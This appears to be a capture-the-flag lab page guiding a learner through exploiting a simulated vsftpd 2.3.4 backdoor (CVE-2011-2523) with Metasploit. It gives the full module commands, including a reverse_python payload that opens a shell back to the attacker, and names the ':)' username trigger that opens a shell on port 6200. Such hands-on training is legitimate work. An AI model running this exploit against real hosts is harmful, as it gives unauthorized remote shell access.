Start the instance above: it runs a service vulnerable to the vsftpd 2.3.4 backdoor (CVE-2011-2523), the one from the
set's tutorial.

- Target host (once the instance is running): `{{ box.main.host }}`
- Port 21: FTP service (banner `vsFTPd 2.3.4`)
- Port 6200: opened by the backdoor once triggered

From your terminal (xterm, same network as the instance):

```
$ msfconsole
msf6 > search vsftpd 2.3.4
msf6 > use exploit/unix/ftp/vsftpd_234_backdoor
msf6 exploit(unix/ftp/vsftpd_234_backdoor) > set RHOSTS {{ box.main.host }}
msf6 exploit(unix/ftp/vsftpd_234_backdoor) > set PAYLOAD cmd/unix/reverse_python
msf6 exploit(unix/ftp/vsftpd_234_backdoor) > set LHOST eth0
msf6 exploit(unix/ftp/vsftpd_234_backdoor) > exploit
```

This module's default payload (`show payloads` lists the others) needs tools the target doesn't have. With
`cmd/unix/reverse_python`, Python — already on the target — opens the callback connection. `LHOST eth0` automatically
picks up your own terminal's address on the network: no need to look it up by hand.

Once you have a shell, the flag sits in the connected user's home directory.

**What this target actually does**: instead of a real, original vsftpd 2.3.4 binary (old, hard to build reproducibly, and
carrying unrelated flaws that aren't relevant here), the container only reproduces the behaviour the Metasploit module
exploits: a `220 (vsFTPd 2.3.4)` banner, then a command shell opened on port 6200 when the username sent contains `:)`.
The `vsftpd_234_backdoor` module therefore works against it normally, without needing to run the historical code.
